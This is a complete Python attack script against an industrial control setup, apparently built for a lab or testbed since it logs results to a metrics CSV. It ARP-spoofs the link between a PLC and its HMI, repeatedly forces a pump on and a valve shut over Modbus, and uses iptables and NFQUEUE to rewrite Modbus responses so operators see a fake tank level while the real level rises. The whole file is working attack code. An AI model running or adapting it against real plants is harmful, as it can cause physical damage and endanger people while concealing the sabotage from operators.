import sys, os, time, threading, csv
sys.path.insert(0, "/app")
from scapy.all import ARP, send, getmacbyip, IP, TCP, Raw
from netfilterqueue import NetfilterQueue
from pymodbus.client import ModbusTcpClient
from shared.config import PLC_IP, HMI_IP, MODBUS_PORT, REG_PUMP, REG_VALVE

label = sys.argv[1] if len(sys.argv) > 1 else "attack"
DURATION, SPOOF_LEVEL, QUEUE_NUM = 45, 45, 1
plc_mac, hmi_mac = getmacbyip(PLC_IP), getmacbyip(HMI_IP)

def arp_poison():
    while True:
        send(ARP(op=2, pdst=HMI_IP, hwdst=hmi_mac, psrc=PLC_IP), verbose=0)
        send(ARP(op=2, pdst=PLC_IP, hwdst=plc_mac, psrc=HMI_IP), verbose=0)
        time.sleep(2)

def force_pump():
    c = ModbusTcpClient(PLC_IP, port=MODBUS_PORT); c.connect()
    while True:
        c.write_register(REG_PUMP, 1); c.write_register(REG_VALVE, 0); time.sleep(0.5)

def handle(pkt):
    d = IP(pkt.get_payload())
    if d.haslayer(TCP) and d.haslayer(Raw):
        raw = bytes(d[Raw].load)
        if d[TCP].sport == MODBUS_PORT and len(raw) >= 11 and raw[7] == 0x03:
            new = bytearray(raw)
            new[9], new[10] = (SPOOF_LEVEL >> 8) & 0xFF, SPOOF_LEVEL & 0xFF
            d[Raw].load = bytes(new)
            del d[IP].len, d[IP].chksum, d[TCP].chksum
            pkt.set_payload(bytes(d))
    pkt.accept()

os.system("sysctl -w net.ipv4.ip_forward=1 >/dev/null")
os.system(f"iptables -I FORWARD -p tcp --sport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
threading.Thread(target=arp_poison, daemon=True).start()
threading.Thread(target=force_pump, daemon=True).start()
nfq = NetfilterQueue(); nfq.bind(QUEUE_NUM, handle)
threading.Thread(target=nfq.run, daemon=True).start()

print(f"[*] full attack running, logging TRUE level for {DURATION}s -> metrics_{label}.csv")
c = ModbusTcpClient(PLC_IP, port=MODBUS_PORT); c.connect()
rows, t0 = [], time.time()
while time.time() - t0 < DURATION:
    r = c.read_holding_registers(0, count=5).registers
    t = round(time.time() - t0, 1)
    rows.append((t, r[0], r[4]))
    print(f"  t={t:4.1f}s  true_level={r[0]:3d}  safety={r[4]}")
    time.sleep(1)
with open(f"/app/metrics_{label}.csv", "w", newline="") as f:
    w = csv.writer(f); w.writerow(["t", "level", "safety"]); w.writerows(rows)
os.system(f"iptables -D FORWARD -p tcp --sport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
send(ARP(op=2, pdst=HMI_IP, hwdst=hmi_mac, psrc=PLC_IP, hwsrc=plc_mac), count=3, verbose=0)
send(ARP(op=2, pdst=PLC_IP, hwdst=plc_mac, psrc=HMI_IP, hwsrc=hmi_mac), count=3, verbose=0)
print(f"[*] saved metrics_{label}.csv ({len(rows)} rows); restored")
